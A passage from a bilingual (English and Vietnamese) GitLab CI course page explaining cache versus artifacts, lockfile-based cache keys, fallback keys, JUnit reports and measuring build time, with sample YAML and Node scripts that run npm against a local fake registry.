</ul>

<h3>What interviewers ask</h3>
<p><strong>1 (intern). "How do cache and artifacts differ?"</strong></p>
<ul>
<li><em>Sample answer:</em> cache is for speed, not guaranteed, usually downloaded libraries. artifacts are job output, stored on GitLab, downloadable by later jobs, with an expiry.</li>
<li><em>Follow-up:</em> "Why not put <code>dist/</code> in the cache?" The cache can miss or return an old copy, and deploy needs exactly the one just built.</li>
<li><em>Common mistake:</em> saying "cache is within one pipeline, artifacts are across pipelines". That is the reverse of typical use.</li>
</ul>
<p><strong>2 (intern/fresher). "We have a cache, why is <code>npm ci</code> still slow?"</strong></p>
<ul>
<li><em>Sample answer:</em> caching <code>.npm</code> removes only the download; <code>npm ci</code> still deletes <code>node_modules</code> and installs again. The cache may also be missing: changed key, different runner, or an ordinary branch not seeing a protected branch's cache.</li>
<li><em>Follow-up:</em> "How would you check?" Read the cache restore part of the log, look at the key name and the runner.</li>
<li><em>Common mistake:</em> switching to <code>npm install</code> for speed and forgetting that it can modify the lockfile.</li>
</ul>
<p><strong>3 (1–2 years). "The report shows a failed test but the job is green. Why?"</strong></p>
<ul>
<li><em>Sample answer:</em> a JUnit report does not change job status; the test command's exit code was swallowed (<code>|| true</code>, or a wrapper script returning 0).</li>
<li><em>Follow-up:</em> "How is <code>allow_failure</code> different?" The job is still marked failed, with a warning, but does not block the pipeline.</li>
<li><em>Common mistake:</em> editing the XML file instead of fixing the exit code.</li>
</ul>
<p><strong>4 (3+ years). "The pipeline is slow. What do you do first, and what are the risks of caching?"</strong></p>
<ul>
<li><em>Sample answer:</em> measure <code>queued_duration</code> and <code>duration</code> per job, find the longest chain, and only then pick cache, DAG, test splitting or more runners. Caches risk poisoning and stale content.</li>
<li><em>Follow-up:</em> "How should a release job treat the cache?" No shared cache; pin versions with the lockfile.</li>
<li><em>Common mistake:</em> proposing to cache everything without measuring compression and upload time.</li>
</ul>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Run <code>node 01-khoa.mjs</code>. Add a commit <code>c6</code> to the <code>cacCommit</code> array that only adds a <code>README.md</code> file compared with <code>v1</code>. Guess hit or miss before rerunning.</li>
<li>In <code>labflow.gitlab-ci.yml</code>, add <code>dependencies: []</code> to the <code>build</code> job, then run <code>node 02-kho.mjs</code>.</li>
<li>Change <code>build</code>'s <code>expire_in</code> to <code>1 week</code>, run <code>node 02-kho.mjs</code> again and read the "3 ngày sau" (3 days later) block.</li>
<li>Run <code>node 04-junit.mjs ../labflow</code> and point out which run GitLab would mark green despite a failed test.</li>
<li>Do "Step-by-step run 2", then use <code>do-job.mjs</code> to compare the <code>test</code> job of the two runs.</li>
</ol><p><strong>Done when:</strong> step 1 prints TRÚNG (hit) on line <code>c6</code>; step 2 the <code>build</code> job no longer has the line "artifact của test"; step 3 the rerun of <code>smoke</code> prints "artifact của build: tải được"; step 4 you point at run C; step 5 you have a before/after time table, even if the cache made nothing faster because the project is tiny.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Cache</span><span class="v">Files kept so you need not download again; losing them only slows you.</span></div>
<div class="kv"><span class="k">Artifact</span><span class="v">Files a job produces, kept by GitLab, downloadable by later jobs or people.</span></div>
<div class="kv"><span class="k">Cache key</span><span class="v">The label of a cache drawer; same label, same content.</span></div>
<div class="kv"><span class="k">Lockfile</span><span class="v">Records the exact version of each library, such as <code>package-lock.json</code>.</span></div>
<div class="kv"><span class="k">expire_in</span><span class="v">After how long an artifact may be deleted.</span></div>
<div class="kv"><span class="k">JUnit report</span><span class="v">An XML file that lets GitLab show each test.</span></div>
<div class="kv"><span class="k">queued_duration</span><span class="v">Seconds a job waited before running.</span></div>
<div class="kv"><span class="k">Cache poisoning</span><span class="v">Planting a malicious file in a cache for another job to use.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>If deleting it only slows you, use <code>cache</code>; if it breaks things, use <code>artifacts</code>.</li>
<li>For Node, cache <code>.npm/</code> keyed on <code>package-lock.json</code>; <code>npm ci</code> always deletes <code>node_modules</code>.</li>
<li>The cache lives on the runner so another runner may miss; artifacts live on GitLab but expire.</li>
<li>A JUnit report only displays; the exit code decides green or red.</li>
<li>Measure queueing time and running time before choosing a fix.</li>
<li>Release jobs should not trust a shared cache, and secrets must never reach an artifact.</li>
</ul>

<a class="link-card" href="https://docs.gitlab.com/ci/caching/" target="_blank" rel="noopener">
  <span class="lc-ico">🗄️</span>
  <span class="lc-body"><span class="lc-title">GitLab — Caching in CI/CD</span><span class="lc-sub">Cache versus artifacts, where the cache is stored, fallback keys, protected-branch separation.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/jobs/job_artifacts/" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">GitLab — Job artifacts</span><span class="lc-sub">Creating, downloading, expiry and access rights of artifacts.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/testing/unit_test_reports/" target="_blank" rel="noopener">
  <span class="lc-ico">✅</span>
  <span class="lc-body"><span class="lc-title">GitLab — Unit test reports</span><span class="lc-sub">artifacts:reports:junit, the Tests tab and limits.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/api/jobs/" target="_blank" rel="noopener">
  <span class="lc-ico">⏱️</span>
  <span class="lc-body"><span class="lc-title">GitLab — Jobs API</span><span class="lc-sub">The duration and queued_duration fields of each job.</span></span>
</a>
<a class="link-card" href="https://docs.npmjs.com/cli/v11/commands/npm-ci" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">npm — npm ci</span><span class="lc-sub">Why it deletes node_modules and never writes the lockfile.</span></span>
</a>
<a class="link-card" href="https://blog.pypi.org/posts/2024-12-11-ultralytics-attack-analysis/" target="_blank" rel="noopener">
  <span class="lc-ico">🕵️</span>
  <span class="lc-body"><span class="lc-title">PyPI — Ultralytics attack analysis</span><span class="lc-sub">The attack through workflows and the build-time cache, with recommendations.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 7 · Bài 7.2 · cache, artifacts, thời gian build</span>
<h2>Cache để đỡ phải làm lại, artifact để job sau có thứ mà dùng — nhầm hai cái là build vừa chậm vừa sai</h2>
<p class="lead">Bài này trả lời: trong GitLab CI, tệp nào nên để vào <code>cache</code> (bộ đệm), tệp nào nên để vào <code>artifacts</code> (tệp kết quả được lưu), và làm sao biết build chậm ở đâu. Học xong bạn viết được cache khoá theo lockfile, artifact có hạn, báo cáo test hiện trên giao diện, và đo được thời gian từng job.</p>

<p>Tình huống tuần đầu thực tập: mentor bảo "job nào cũng tải lại thư viện, em thêm cache đi". Bạn thêm vài dòng, pipeline xanh. Tuần sau job deploy báo thiếu thư mục <code>dist</code>, vì bạn để kết quả build vào cache. Bài này giúp bạn không rơi vào cảnh đó.</p>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-5-1-cache-mua-gi">GitHub Actions 5.1</a>, <a href="/courses/github-actions/learn?lessonSlug=ga-5-2-khoa-cache">5.2 — khoá cache</a> và <a href="/courses/github-actions/learn?lessonSlug=ga-5-4-artifact">5.4 — artifact</a>: cache chỉ để tăng tốc, khoá cache quyết định khi nào trúng, còn artifact là kết quả cần giữ. GitLab khác ở ba chỗ: cache mặc định nằm <em>trên máy runner</em> (máy chạy job), job ở chặng sau <em>tự tải</em> artifact mà bạn không viết dòng nào, và báo cáo test là một khoá có sẵn trong YAML (tệp cấu hình).</p></div>

<p>Cần có sẵn: thư mục <code>jgc-lab</code> (đã cài <code>js-yaml</code>), project <code>labflow</code> và runner tag <code>jgc-lab</code> từ <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">bài 0.1</a>; biết viết job (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-2-gitlab-ci-yml">bài 6.2</a>) và <code>needs</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-1-needs-dag">bài 7.1</a>); Node 22 trở lên. Tạo thư mục <code>jgc-lab/b72</code> để chứa các tệp của bài.</p>

<h3>Liên tưởng: tủ đồ chung và thùng hàng chuyển ca</h3>
<p><strong>Cache</strong> giống tủ đồ dùng chung trong xưởng. Ai cần cờ lê thì mở tủ lấy, khỏi chạy ra chợ mua. Tủ trống cũng không sao: mua lại, chỉ mất thời gian.</p>
<p><strong>Artifact</strong> giống thùng hàng ca sáng đóng lại giao cho ca chiều. Thùng có phiếu ghi ai đóng, đóng lúc nào, giữ tới bao giờ. Mất thùng thì ca chiều không làm được việc.</p>
<p>Một câu để tự kiểm: <em>"Nếu xoá sạch thứ này, pipeline chỉ chậm đi, hay hỏng?"</em> Chỉ chậm đi thì là cache. Hỏng thì là artifact.</p>
<table>
<thead><tr><th>Câu hỏi</th><th><code>cache</code></th><th><code>artifacts</code></th></tr></thead>
<tbody>
<tr><td>Dùng cho</td><td>Thư viện tải từ internet</td><td>Kết quả build, báo cáo, tệp cần xem hoặc tải sau này</td></tr>
<tr><td>Nằm ở đâu</td><td>Trên máy runner; lên kho S3 nếu bật distributed cache (cache dùng chung giữa các runner)</td><td>Trên máy chủ GitLab, tải về được</td></tr>
<tr><td>Có chắc còn không</td><td><strong>Không bảo đảm</strong></td><td>Còn tới khi hết hạn hoặc bị xoá</td></tr>
<tr><td>Job sau nhận thế nào</td><td>Job nào khai cùng khoá thì thử lấy</td><td>Mặc định tải hết artifact của các stage (chặng) trước; job có <code>needs</code> thì chỉ tải của job kể trong <code>needs</code></td></tr>
<tr><td>Qua pipeline khác</td><td>Có, đó là mục đích chính</td><td>Mặc định đi trong một pipeline</td></tr>
</tbody>
</table>
<p>Nhớ <code>needs</code> ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-1-needs-dag">bài 7.1</a>: job có <code>needs</code> chỉ tải artifact của các job kể trong <code>needs</code>, không tải của mọi chặng trước; <code>needs: []</code> thì không tải gì.</p>
<p>Tài liệu GitLab nói thẳng: cache là một tối ưu, không bảo đảm lúc nào cũng chạy, nên job phải tự tạo lại được tệp nếu cache trống.</p>

<h3>Đường đi của một job: thứ gì tới trước</h3>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">chờ runner, kéo ảnh, lấy mã</span><span class="lz-d">Chưa dòng script nào của bạn chạy, nhưng đã tốn giờ.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">khôi phục cache</span><span class="lz-d">Tìm theo khoá, giải nén vào thư mục dự án.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">tải artifact</span><span class="lz-d">Tới SAU cache. Trùng đường dẫn thì artifact đè lên cache.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">before_script, script, after_script</span><span class="lz-d">Phần việc của bạn.</span></div>
<div class="lz-step"><span class="lz-k">Bước 5</span><span class="lz-t">lưu cache, tải artifact lên</span><span class="lz-d">Tệp tạo trong after_script cũng được tính.</span></div>
</div>
<p>Hệ quả của bước 3: đừng để cùng một đường dẫn vừa trong <code>cache</code> vừa trong <code>artifacts</code>. Bạn sẽ không biết mình đang đọc bản nào.</p>

<h3>Vì sao build chậm: tách ra rồi mới chữa</h3>
<p>"Build chậm" giống câu "đi học mất lâu quá". Chậm vì chờ xe, vì kẹt đường, hay vì đi bộ từ cổng vào lớp? Mỗi nguyên nhân một cách chữa khác nhau.</p>
<table>
<thead><tr><th>Giờ mất ở đâu</th><th>Dấu hiệu</th><th>Cache có giúp không</th><th>Hướng chữa</th></tr></thead>
<tbody>
<tr><td>Chờ runner</td><td>Job nằm <code>pending</code> lâu</td><td>Không</td><td>Thêm runner hoặc tăng <code>concurrent</code> (số job chạy cùng lúc), bớt job thừa</td></tr>
<tr><td>Kéo ảnh</td><td>Log đứng ở đoạn tải image</td><td>Không</td><td>Ảnh nhỏ hơn, runner giữ lại ảnh</td></tr>
<tr><td>Cài thư viện</td><td><code>npm ci</code> chạy lâu ở mọi job</td><td>Có</td><td>Cache thư mục tải của npm</td></tr>
<tr><td>Test, build</td><td>Phần <code>script</code> chiếm hầu hết</td><td>Ít</td><td>Chia test, DAG (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-1-needs-dag">bài 7.1</a>)</td></tr>
<tr><td>Đóng gói, tải lên</td><td>Đoạn cuối log kéo dài</td><td>Có thể làm tệ hơn</td><td>Thu hẹp <code>paths</code> của cache và artifact</td></tr>
</tbody>
</table>
<p>Chú ý dòng cuối: cache cũng phải nén, tải xuống, giải nén, tải lên. Cache một thư mục to mà ít khi dùng thì job chậm hơn khi không cache. Chỉ có đo mới biết.</p>

<h3>Tệp CI của bài: LabFlow có cache, artifact và báo cáo test</h3>
<p>Lưu thành <code>jgc-lab/b72/labflow.gitlab-ci.yml</code>:</p>
<pre><code class="language-yaml">stages: [test, build, smoke]

default:
  image: node:22
  tags: [jgc-lab]
  cache:
    key:
      files: [package-lock.json]
      prefix: npm
    paths: [.npm/]
    policy: pull
  before_script:
    - npm ci --cache .npm --prefer-offline

test:
  stage: test
  cache:
    key:
      files: [package-lock.json]
      prefix: npm
    paths: [.npm/]
    policy: pull-push
  script:
    - mkdir -p bao-cao
    - node --test --test-reporter=spec --test-reporter-destination=stdout --test-reporter=junit --test-reporter-destination=bao-cao/junit.xml
  artifacts:
    when: always
    paths: [bao-cao/]
    reports:
      junit: bao-cao/junit.xml
    expire_in: 1 week

build:
  stage: build
  script:
    - mkdir -p dist/ci
    - cp -r src package.json package-lock.json dist/
    - cp ci/smoke.sh dist/ci/
  artifacts:
    paths: [dist/]
    expire_in: 1 day

smoke:
  stage: smoke
  dependencies: [build]
  cache: []
  before_script: []
  script:
    - bash dist/ci/smoke.sh</code></pre>
<p>Đọc từ trên xuống:</p>
<ul>
<li><code>default.cache</code>: mọi job dùng cache khoá theo <code>package-lock.json</code> (tệp ghi chính xác phiên bản từng thư viện), thư mục <code>.npm/</code>, và <code>policy: pull</code> (chỉ đọc).</li>
<li><code>test</code> là job duy nhất được ghi cache (<code>pull-push</code>). Khai <code>cache</code> ở job là <em>thay cả khối</em> trong <code>default</code>, nên phải viết lại đủ khoá và đường dẫn.</li>
<li><code>test</code> xuất báo cáo JUnit (định dạng XML ghi kết quả test mà nhiều công cụ đọc được) và giữ một tuần.</li>
<li><code>build</code> đóng thư mục <code>dist/</code> làm artifact, giữ một ngày.</li>
<li><code>smoke</code> chỉ lấy artifact của <code>build</code> (<code>dependencies</code>), tắt cache bằng <code>cache: []</code> và bỏ <code>npm ci</code>.</li>
</ul>
<p>Máy soạn không có GitLab, nhưng các lệnh trong tệp đã được chạy thật trên bản sao sạch của LabFlow, artifact chép tay giữa các job:</p>
<div class="out">job test: mã thoát 0
  ℹ tests 2
  ℹ pass 2
  ℹ fail 0
  bao-cao/junit.xml có: true
job build: mã thoát 0
job smoke: mã thoát 0
  200 /health
  200 /api/phong
  200 /api/trung?phong=A1&amp;tu=8&amp;den=10
  SMOKE OK</div>

<h3>Cache theo khoá lockfile</h3>
<p><strong>Khoá cache</strong> (cache key) là cái nhãn dán trên ngăn tủ. Cùng nhãn thì mở cùng ngăn. Câu hỏi khó là: khi nào nên đổi nhãn? Câu trả lời tốt cho Node: khi danh sách thư viện đổi, tức là khi lockfile đổi.</p>
<div class="kv-grid">
<div class="kv"><span class="k">cache:key:files</span><span class="v">Khoá là mã băm (SHA, dấu vân tay) tính từ NỘI DUNG các tệp kể tên. Tối đa 10 tệp.</span></div>
<div class="kv"><span class="k">cache:key:prefix</span><span class="v">Chữ gắn trước mã băm, ví dụ <code>npm</code>, để phân biệt các loại cache.</span></div>
<div class="kv"><span class="k">Không có tệp nào</span><span class="v">Khoá rơi về <code>default</code> (có prefix thì thành <code>npm-default</code>).</span></div>
<div class="kv"><span class="k">cache:paths</span><span class="v">Đường dẫn trong thư mục dự án. Không trỏ ra ngoài được.</span></div>
</div>
<p>Vì không trỏ ra ngoài được, bạn không cache được <code>~/.npm</code> (chỗ npm mặc định cất tệp đã tải). Cách làm tài liệu GitLab khuyên: bảo npm cất vào <code>.npm/</code> trong dự án bằng <code>npm ci --cache .npm --prefer-offline</code> (ưu tiên dùng tệp có sẵn, thiếu mới tải).</p>
<p>Chương trình sau mô phỏng khoá đổi qua năm commit. Lưu <code>01-khoa.mjs</code> cạnh tệp CI:</p>
<pre><code class="language-javascript">// MÔ PHỎNG: khoá cache đổi khi nào. Chạy: node 01-khoa.mjs
import fs from 'node:fs';
import crypto from 'node:crypto';
import yaml from 'js-yaml';

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (cache:key:files, prefix)');
const ci = yaml.load(fs.readFileSync(new URL('./labflow.gitlab-ci.yml', import.meta.url), 'utf8'));
const { files, prefix } = ci.default.cache.key;

// Khoá tính từ NỘI DUNG các tệp được kể tên. Tệp không có thì bỏ qua; không có tệp nào thì "default".
// Hàm băm ở đây là sha256 do ta chọn: chuỗi thật GitLab sinh ra sẽ khác.
function khoa(repo) {
  const co = files.filter((t) =&gt; t in repo);
  if (co.length === 0) return &#96;&#36;{prefix}-default&#96;;
  const bam = crypto.createHash('sha256');
  for (const t of co) bam.update(repo[t]);
  return &#96;&#36;{prefix}-&#36;{bam.digest('hex').slice(0, 12)}&#96;;
}

const v1 = { 'package-lock.json': 'ms@2.1.3', 'src/server.mjs': 'bản 1' };
const cacCommit = [
  ['c1  commit đầu', v1],
  ['c2  chỉ sửa src/', { ...v1, 'src/server.mjs': 'bản 2' }],
  ['c3  thêm một gói (lockfile đổi)', { ...v1, 'package-lock.json': 'ms@2.1.3 + zod' }],
  ['c4  gỡ gói đó (lockfile như cũ)', v1],
  ['c5  quên commit lockfile', { 'src/server.mjs': 'bản 1' }],
];

const daCo = new Set();
for (const [ten, repo] of cacCommit) {
  const k = khoa(repo);
  console.log(&#96;&#36;{ten.padEnd(34)} &#36;{k.padEnd(18)} &#36;{daCo.has(k) ? 'TRÚNG' : 'TRƯỢT'}&#96;);
  daCo.add(k);
}

console.log('&#92;nNếu viết key: $CI_COMMIT_REF_SLUG (theo nhánh) thay vì theo tệp:');
for (const nhanh of ['main', 'feature-dat-phong', 'fix-gio'])
  console.log(&#96;  nhánh &#36;{nhanh.padEnd(18)} -&gt; khoá "&#36;{nhanh}" (đổi lockfile KHÔNG đổi khoá)&#96;);</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (cache:key:files, prefix)
c1  commit đầu                     npm-2083576c5af8   TRƯỢT
c2  chỉ sửa src/                   npm-2083576c5af8   TRÚNG
c3  thêm một gói (lockfile đổi)    npm-ee39de828e9f   TRƯỢT
c4  gỡ gói đó (lockfile như cũ)    npm-2083576c5af8   TRÚNG
c5  quên commit lockfile           npm-default        TRƯỢT

Nếu viết key: $CI_COMMIT_REF_SLUG (theo nhánh) thay vì theo tệp:
  nhánh main               -&gt; khoá "main" (đổi lockfile KHÔNG đổi khoá)
  nhánh feature-dat-phong  -&gt; khoá "feature-dat-phong" (đổi lockfile KHÔNG đổi khoá)
  nhánh fix-gio            -&gt; khoá "fix-gio" (đổi lockfile KHÔNG đổi khoá)</div>
<p>Mô phỏng giữ đúng luật: khoá theo nội dung tệp, thiếu tệp thì về <code>default</code>. Nó <strong>bỏ qua</strong> thuật toán băm thật của GitLab và phần đuôi <code>-protected</code>/<code>-non_protected</code> (nói ở dưới). Đọc dòng c4: gỡ gói đi, lockfile trở lại như cũ, cache cũ lại trúng.</p>
<p><strong>Nếu… thì sao</strong> bạn quên commit lockfile (c5)? Khoá thành <code>npm-default</code>, và <code>npm ci</code> cũng từ chối chạy vì không có lockfile.</p>

<h3>Chạy thử từng bước 1: cache .npm tiết kiệm đúng cái gì</h3>
<p>Đoạn này chạy <code>npm</code> thật. Để không cần mạng, nó dựng một <strong>registry</strong> (kho gói) giả trên <code>127.0.0.1:20400</code> với vài gói tự đóng, đếm xem npm phải tải bao nhiêu tệp nén (tarball). Lưu <code>03-npm-cache.mjs</code>:</p>
<pre><code class="language-javascript">// CHẠY THẬT npm ci với một registry giả trên 127.0.0.1 (3–4 gói tự tạo). Chạy: node 03-npm-cache.mjs
// Mỗi yêu cầu bị làm chậm 300 ms (số ta tự đặt, giả làm mạng xa).
import fs from 'node:fs';
import path from 'node:path';
import http from 'node:http';
import crypto from 'node:crypto';
import { execFile, execFileSync } from 'node:child_process';
import { promisify } from 'node:util';

const CONG = 20400;
const REG = &#96;http://127.0.0.1:&#36;{CONG}/&#96;;
const goc = fs.mkdtempSync(path.join(process.cwd(), 'tam-reg-'));
const env = {
  ...process.env, npm_config_registry: REG, npm_config_audit: 'false', npm_config_fund: 'false',
  npm_config_update_notifier: 'false', npm_config_userconfig: path.join(goc, 'trong-1'),
  npm_config_globalconfig: path.join(goc, 'trong-2'), npm_config_cache: path.join(goc, 'cache-dong-goi'),
};

// 1) tạo 4 gói thật bằng npm pack
const goi = new Map();
for (const ten of ['lf-lich', 'lf-phong', 'lf-thiet-bi', 'lf-iot']) {
  const d = path.join(goc, 'nguon', ten);
  fs.mkdirSync(d, { recursive: true });
  fs.writeFileSync(path.join(d, 'package.json'), JSON.stringify({ name: ten, version: '1.0.0' }));
  fs.writeFileSync(path.join(d, 'index.js'), &#96;module.exports = '&#36;{ten}';&#92;n&#96;);
  const tep = execFileSync('npm', ['pack', '--silent'], { cwd: d, env, encoding: 'utf8' }).trim();
  const du = fs.readFileSync(path.join(d, tep));
  goi.set(ten, { du, integrity: &#96;sha512-&#36;{crypto.createHash('sha512').update(du).digest('base64')}&#96; });
}

// 2) registry giả: đếm yêu cầu
let dem = { meta: 0, tgz: 0 };
const server = http.createServer((req, res) =&gt; {
  setTimeout(() =&gt; {
    const [ten, , tep] = req.url.slice(1).split('/');
    const g = goi.get(ten);
    if (!g) { res.writeHead(404); return res.end('{}'); }
    if (tep) { dem.tgz++; return res.end(g.du); }
    dem.meta++;
    res.setHeader('content-type', 'application/json');
    res.end(JSON.stringify({ name: ten, 'dist-tags': { latest: '1.0.0' }, versions: {
      '1.0.0': { name: ten, version: '1.0.0', dist: { tarball: &#96;&#36;{REG}&#36;{ten}/-/&#36;{ten}-1.0.0.tgz&#96;, integrity: g.integrity } } } }));
  }, 300);
});

const chay = promisify(execFile);
const du = path.join(goc, 'du-an');
const cache = path.join(du, '.npm');
const datGoi = (ds) =&gt; fs.writeFileSync(path.join(du, 'package.json'), JSON.stringify(
  { name: 'labflow', version: '0.1.0', dependencies: Object.fromEntries(ds.map((t) =&gt; [t, '1.0.0'])) }, null, 2));
const khoaLai = () =&gt; chay('npm', ['install', '--package-lock-only'], { cwd: du, env, timeout: 15000 });

async function job(tieuDe) {
  dem = { meta: 0, tgz: 0 };
  const t0 = Date.now();
  await chay('npm', ['ci', '--cache', '.npm', '--prefer-offline'], { cwd: du, env, timeout: 15000 });
  const ms = Date.now() - t0;
  const n = fs.readdirSync(path.join(du, 'node_modules')).filter((x) =&gt; !x.startsWith('.')).length;
  console.log(&#96;&#36;{tieuDe}&#92;n  tải tarball: &#36;{dem.tgz}, hỏi thông tin gói: &#36;{dem.meta}, node_modules có &#36;{n} gói, &#36;{ms} ms&#96;);
}

try {
  await new Promise((ok, hong) =&gt; server.once('error', hong).listen(CONG, '127.0.0.1', ok));
  fs.mkdirSync(du);
  datGoi(['lf-lich', 'lf-phong', 'lf-thiet-bi']);
  await khoaLai(); // tạo package-lock.json (dùng cache riêng, không phải .npm)

  console.log(&#96;npm &#36;{execFileSync('npm', ['-v'], { env, encoding: 'utf8' }).trim()}&#96;);
  await job('A. container mới, chưa có .npm');

  fs.rmSync(path.join(du, 'node_modules'), { recursive: true });
  await job('B. container mới, .npm được khôi phục từ cache');

  fs.writeFileSync(path.join(du, 'node_modules', 'sot-lai.txt'), 'x');
  await job('C. node_modules còn sót từ trước');
  console.log(&#96;  tệp sot-lai.txt còn không: &#36;{fs.existsSync(path.join(du, 'node_modules', 'sot-lai.txt'))}&#96;);

  datGoi(['lf-lich', 'lf-phong', 'lf-thiet-bi', 'lf-iot']);
  await khoaLai();
  fs.rmSync(path.join(du, 'node_modules'), { recursive: true });
  await job('D. thêm 1 gói, dùng lại .npm cũ');

  fs.rmSync(cache, { recursive: true });
  fs.rmSync(path.join(du, 'node_modules'), { recursive: true });
  await job('E. thêm 1 gói, cache trượt hẳn (khoá mới, không có dự phòng)');
} finally {
  server.closeAllConnections();
  server.close();
  fs.rmSync(goc, { recursive: true, force: true });
}</code></pre>
<p>Chạy <code>node 03-npm-cache.mjs</code>. Đo trên máy soạn (macOS arm64, Node 26.8.1), một lần chạy, máy bạn sẽ khác về số ms:</p>
<div class="out">npm 11.19.0
A. container mới, chưa có .npm
  tải tarball: 3, hỏi thông tin gói: 0, node_modules có 3 gói, 552 ms
B. container mới, .npm được khôi phục từ cache
  tải tarball: 0, hỏi thông tin gói: 0, node_modules có 3 gói, 222 ms
C. node_modules còn sót từ trước
  tải tarball: 0, hỏi thông tin gói: 0, node_modules có 3 gói, 215 ms
  tệp sot-lai.txt còn không: false
D. thêm 1 gói, dùng lại .npm cũ
  tải tarball: 1, hỏi thông tin gói: 0, node_modules có 4 gói, 568 ms
E. thêm 1 gói, cache trượt hẳn (khoá mới, không có dự phòng)
  tải tarball: 4, hỏi thông tin gói: 0, node_modules có 4 gói, 569 ms</div>
<p>Năm điều đọc được:</p>
<ul>
<li>A so với B: có <code>.npm/</code> thì không phải tải tệp nào.</li>
<li>B vẫn phải giải nén và dựng <code>node_modules</code>. Cache không làm <code>npm ci</code> biến mất.</li>
<li>C: <code>npm ci</code> <strong>xoá</strong> <code>node_modules</code> có sẵn rồi mới cài. Vì thế cache <code>node_modules</code> mà vẫn gọi <code>npm ci</code> là công cốc.</li>
<li>D: thêm một gói mà dùng lại cache cũ thì chỉ tải một tệp.</li>
<li>E: cache trượt hẳn thì tải đủ bốn. Số ms của D và E gần nhau vì npm tải song song và registry giả chỉ chậm 300 ms mỗi lần. Số tệp tải mới là điều đáng tin ở đây.</li>
</ul>
<p>Với <code>cache:key:files</code> viết như tệp CI của bài, đổi lockfile là sang khoá mới chưa có gì, tức là tình huống E. Muốn được như tình huống D (lấy cache cũ, chỉ tải phần thiếu) có hai cách.</p>
<p><strong>Cách 1: giữ khoá theo lockfile, thêm <code>fallback_keys</code></strong> (khoá dự phòng, tối đa năm cái, thử lần lượt, trúng cái đầu thì dừng). <code>key:files</code> đi cùng <code>fallback_keys</code> được. Điều kiện: khoá dự phòng phải là khoá <em>có job thật sự ghi vào</em>. GitLab không tự đổ gì vào khoá dự phòng, và bạn cũng không đoán được mã băm của lockfile cũ. Vì thế ở đây có thêm job <code>nap-cache-chung</code> ghi vào <code>npm-chung</code>:</p>
<pre><code class="language-yaml">test:
  before_script:
    - npm ci --cache .npm --prefer-offline
  script: [./ci/test.sh]
  cache:
    key:
      files: [package-lock.json]
      prefix: npm
    fallback_keys:
      - npm-chung
    paths: [.npm/]

nap-cache-chung:
  rules:
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH
  script:
    - npm ci --cache .npm --prefer-offline
  cache:
    key: npm-chung
    paths: [.npm/]</code></pre>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">main nạp cache chung</span><span class="lz-d"><code>nap-cache-chung</code> ghi các gói đã tải vào <code>npm-chung</code>.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">lockfile đổi</span><span class="lz-d">Khoá <code>npm-&lt;mã băm mới&gt;</code> chưa có cache.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">thử khoá dự phòng</span><span class="lz-d"><code>test</code> lấy <code>npm-chung</code>, npm chỉ tải gói còn thiếu.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">lưu theo khoá mới</span><span class="lz-d">Cuối job ghi vào <code>npm-&lt;mã băm mới&gt;</code>, không ghi vào <code>npm-chung</code>.</span></div>
</div>
<p>Đoạn này đứng riêng để dễ đọc. Ghép vào tệp CI của bài thì nhớ rằng <code>default.cache</code> đang là <code>pull</code>: job <code>test</code> vẫn cần <code>policy: pull-push</code>.</p>
<p><strong>Cách 2: dùng khoá theo nhánh.</strong> Lockfile đổi mà khoá giữ nguyên, nên cache cũ của nhánh vẫn lấy được. Nhánh mới chưa có cache nào thì <code>fallback_keys</code> trỏ sang cache của nhánh mặc định, do chính job <code>test</code> trên nhánh đó ghi:</p>
<pre><code class="language-yaml">test:
  before_script:
    - npm ci --cache .npm --prefer-offline
  script: [./ci/test.sh]
  cache:
    - key: npm-$CI_COMMIT_REF_SLUG
      fallback_keys:
        - npm-$CI_DEFAULT_BRANCH
      paths: [.npm/]
      when: always</code></pre>
<p><code>$CI_COMMIT_REF_SLUG</code> là tên nhánh đã đổi thành dạng an toàn. <code>when: always</code> bảo lưu cache cả khi job đỏ; mặc định chỉ lưu khi job thành công (<code>on_success</code>).</p>
<p><strong>Chọn cái nào?</strong> Mặc định dùng khoá theo lockfile. Dùng khoá theo nhánh khi bạn muốn tái dùng cache cũ lúc lockfile đổi và chấp nhận cache phình dần (gói không còn dùng vẫn nằm lại trong <code>.npm/</code>).</p>
